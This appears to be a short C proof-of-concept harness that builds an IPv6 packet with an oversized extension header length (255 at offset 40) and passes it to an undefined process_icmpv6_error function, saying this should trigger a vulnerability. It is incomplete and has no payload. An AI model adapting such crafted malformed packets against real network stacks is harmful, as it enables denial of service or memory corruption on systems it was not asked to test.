#include <stdio.h>
#include <stdint.h>
#include <string.h>

#define MAX_PACKET_SIZE 1280

void process_icmpv6_error(uint8_t *packet, size_t packet_len);

int main() {
    uint8_t packet[MAX_PACKET_SIZE] = {0};
    size_t packet_len = 40; // Set to minimum length to avoid underflow
    packet[40] = 255; // Set extension header length to a large value

    process_icmpv6_error(packet, packet_len); // This should trigger the vulnerability
    return 0;
}
